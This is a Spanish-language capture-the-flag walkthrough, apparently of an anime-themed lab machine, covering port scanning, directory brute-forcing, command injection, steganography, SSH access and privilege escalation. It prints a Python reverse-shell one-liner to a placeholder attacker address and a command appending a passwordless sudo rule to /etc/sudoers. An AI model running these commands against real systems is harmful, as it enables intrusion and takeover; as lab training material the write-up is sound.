# Enumeración con Nmap

Comenzamos con la fase de escaneo de puertos usando la herramienta `nmap`:

```bash
nmap -p- --open -n -Pn --min-rate 5000 -sCV -sS <TARGET-IP> -oN <NAME> -vvv
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo1.png" style="max-width:100%; border-radius:8px;">

Como podemos observar, encontramos **dos puertos abiertos**:

* **80/tcp**: HTTP
* **22/tcp**: SSH

---

# Enumeración de Directorios (Gobuster)

Usamos `gobuster` para hacer fuerza bruta de directorios:

```bash
gobuster dir -u http://<TARGET-IP> -w /usr/share/wordlists/dirb/common.txt
```

Resultados iniciales:

<img src="/budahacksecurity/uploads/md_images/boku/bakugo2.png" style="max-width:100%; border-radius:8px;">

Descubrimos el directorio `/assets`. Al acceder a él, no se muestra nada útil.

Realizamos fuerza bruta dentro del directorio `assets`:

```bash
gobuster dir -u http://<TARGET-IP>/assets -w /usr/share/wordlists/dirb/common.txt
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo3.png" style="max-width:100%; border-radius:8px;">

Dentro del directorio `/assets`, encontramos un archivo llamado `index.php`.

---

# Enumeración de Directorios (Dirsearch)

Ejecutamos `dirsearch` para buscar archivos o vulnerabilidades adicionales:

```bash
dirsearch -u http://<TARGET-IP>/assets
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo4.png" style="max-width:100%; border-radius:8px;">

Aquí detectamos una **vulnerabilidad de inyección de comandos** en `index.php`.

---

# Explotación de Inyección de Comandos

Mientras interactuamos con la vulnerabilidad, encontramos texto codificado en **Base64**.
Usamos `CyberChef` para decodificarlo.

<img src="/budahacksecurity/uploads/md_images/boku/bakugo7.png" style="max-width:100%; border-radius:8px;">

Una vez comprendida la vulnerabilidad, procedemos a subir una **reverse shell en Python**:

```bash
python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<YOUR-IP>",<PORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo8.png" style="max-width:100%; border-radius:8px;">

Logramos obtener acceso exitosamente a la máquina.

---

# Descubrimiento de Información

### Archivos Interesantes

Mientras exploramos el sistema, encontramos un directorio que contiene imágenes:

<img src="/budahacksecurity/uploads/md_images/boku/bakugo9.png" style="max-width:100%; border-radius:8px;">

Copiamos las imágenes a nuestra máquina local para un análisis más profundo:

```bash
scp usuario@<TARGET-IP>:/path/to/images .
```

### Contraseñas Codificadas

También encontramos un archivo que contiene una contraseña codificada en Base64:

<img src="/budahacksecurity/uploads/md_images/boku/bakugo11.png" style="max-width:100%; border-radius:8px;">

Decodificamos la contraseña:

```bash
echo "<encoded-password>" | base64 -d
```

---

# Análisis de Esteganografía

Mientras analizamos la imagen `0neforall.jpg`, notamos que contiene un error.
Usamos `hexeditor` para inspeccionar su contenido:

```bash
hexeditor 0neforall.jpg
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo13.png" style="max-width:100%; border-radius:8px;">

La cabecera indica que la imagen en realidad está en **formato PNG**.
Solucionamos el problema cambiando la cabecera a **JPG**.

<img src="/budahacksecurity/uploads/md_images/boku/bakugo14.png" style="max-width:100%; border-radius:8px;">

### Extracción con Steghide

Usamos `steghide` para extraer datos ocultos de la imagen:

```bash
steghide extract -sf 0neforall.jpg
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo16.png" style="max-width:100%; border-radius:8px;">

Esto revela el **usuario y la contraseña** necesarios para acceder al servicio SSH.

---

# Acceso SSH

Nos conectamos a la máquina usando las credenciales extraídas:

```bash
ssh usuario@<TARGET-IP>
```

<img src="/budahacksecurity/uploads/md_images/boku/bakugo17.png" style="max-width:100%; border-radius:8px;">

---

# Escalada de Privilegios

Identificamos que el usuario puede ejecutar un script con privilegios elevados.
Modificamos el archivo `sudoers` para otorgar a nuestro usuario privilegios de superusuario:

```bash
deku ALL=NOPASSWD: ALL >> /etc/sudoers
```

Finalmente, obtenemos **acceso root** y recuperamos la segunda flag.

<img src="/budahacksecurity/uploads/md_images/boku/bakugo18.png" style="max-width:100%; border-radius:8px;">

---

# Conclusión

Completamos exitosamente el **acceso inicial, la explotación y la escalada de privilegios**, obteniendo las flags requeridas.
